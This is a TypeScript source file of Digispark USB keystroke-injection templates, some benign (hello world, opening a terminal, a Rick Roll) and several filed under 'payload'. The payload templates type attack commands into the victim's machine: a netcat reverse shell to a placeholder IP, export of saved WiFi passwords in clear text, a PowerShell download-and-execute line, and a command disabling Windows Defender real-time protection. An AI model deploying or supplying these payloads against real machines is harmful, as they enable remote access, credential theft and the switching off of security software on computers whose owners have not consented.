// Digispark Code Templates

export interface CodeTemplate {
  id: string;
  name: string;
  description: string;
  category: 'basic' | 'keyboard' | 'payload' | 'automation' | 'utility';
  code: string;
  tags?: string[];
}

export const CODE_TEMPLATES: CodeTemplate[] = [
  {
    id: 'blank',
    name: 'Blank Template',
    description: 'Empty Digispark template with basic setup',
    category: 'basic',
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Your code here
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'hello-world',
    name: 'Hello World',
    description: 'Simple text output example',
    category: 'basic',
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  DigiKeyboard.print("Hello, World!");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'open-cmd',
    name: 'Open Command Prompt',
    description: 'Opens Windows Command Prompt',
    category: 'automation',
    tags: ['windows', 'cmd'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open Run dialog
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  // Type cmd
  DigiKeyboard.print("cmd");
  DigiKeyboard.delay(300);
  // Press Enter
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(500);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'open-terminal',
    name: 'Open Terminal (Mac/Linux)',
    description: 'Opens terminal on Mac or Linux',
    category: 'automation',
    tags: ['mac', 'linux', 'terminal'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open Spotlight/Terminal (Mac)
  DigiKeyboard.sendKeyStroke(KEY_SPACE, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("terminal");
  DigiKeyboard.delay(300);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(500);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'reverse-shell',
    name: 'Reverse Shell Payload',
    description: 'Opens reverse shell connection (educational)',
    category: 'payload',
    tags: ['security', 'netcat'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open terminal
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("cmd");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1000);
  // Run reverse shell command
  DigiKeyboard.print("nc -e /bin/sh YOUR_IP 4444");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'wifi-stealer',
    name: 'WiFi Password Stealer',
    description: 'Extracts saved WiFi passwords (Windows)',
    category: 'payload',
    tags: ['windows', 'wifi'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open Command Prompt as Admin
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("cmd");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1000);
  // Export WiFi passwords
  DigiKeyboard.print("netsh wlan export profile key=clear");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(500);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'keylogger-basic',
    name: 'Basic Keylogger',
    description: 'Simple keylogger example (educational)',
    category: 'payload',
    tags: ['keylogger'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open notepad
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("notepad");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1000);
  // Note: This is a basic example
  // Real keylogging requires more complex implementation
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'download-execute',
    name: 'Download & Execute',
    description: 'Downloads and executes a file',
    category: 'payload',
    tags: ['download', 'execute'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open PowerShell
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("powershell");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1000);
  // Download and execute
  DigiKeyboard.print("Invoke-WebRequest -Uri 'URL' -OutFile 'file.exe'; Start-Process 'file.exe'");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'disable-defender',
    name: 'Disable Windows Defender',
    description: 'Temporarily disables Windows Defender',
    category: 'payload',
    tags: ['windows', 'defender'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open PowerShell as Admin
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("powershell");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1000);
  // Disable Defender
  DigiKeyboard.print("Set-MpPreference -DisableRealtimeMonitoring $true");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'message-spam',
    name: 'Message Spammer',
    description: 'Spams a message multiple times',
    category: 'utility',
    tags: ['spam', 'message'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open notepad
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("notepad");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1000);
  
  // Spam message 10 times
  for (int i = 0; i < 10; i++) {
    DigiKeyboard.print("This is spam message #");
    DigiKeyboard.print(String(i + 1));
    DigiKeyboard.sendKeyStroke(KEY_ENTER);
    DigiKeyboard.delay(200);
  }
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'rickroll',
    name: 'Rick Roll',
    description: 'Opens Rick Roll video in browser',
    category: 'utility',
    tags: ['fun', 'browser'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open browser
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("https://www.youtube.com/watch?v=dQw4w9WgXcQ");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'key-combo',
    name: 'Key Combination Example',
    description: 'Demonstrates key combinations (Ctrl+Alt+Del)',
    category: 'keyboard',
    tags: ['keys', 'combo'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Press Ctrl+Alt+Del
  DigiKeyboard.sendKeyStroke(KEY_DELETE, MOD_CONTROL_LEFT | MOD_ALT_LEFT);
  DigiKeyboard.delay(500);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'typing-speed',
    name: 'Typing Speed Test',
    description: 'Types a predefined text quickly',
    category: 'utility',
    tags: ['typing', 'test'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Open notepad
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  DigiKeyboard.print("notepad");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(1000);
  
  // Type text
  DigiKeyboard.print("The quick brown fox jumps over the lazy dog.");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
  // Empty loop
}
`,
  },
  {
    id: 'screenshot',
    name: 'Take Screenshot',
    description: 'Takes a screenshot (Windows)',
    category: 'utility',
    tags: ['windows', 'screenshot'],
    code: `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Take screenshot (Windows)
  DigiKeyboard.sendKeyStroke(KEY_PRINTSCREEN);
  DigiKeyboard.delay(500);
  // Or use Win+Shift+S for Snipping Tool
  DigiKeyboard.sendKeyStroke(KEY_S, MOD_GUI_LEFT | MOD_SHIFT_LEFT);
}

void loop() {
  // Empty loop
}
`,
  },
];

export const BOILERPLATE_CODE = `#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.delay(2000);
  // Your code here
}

void loop() {
  // Empty loop
}
`;




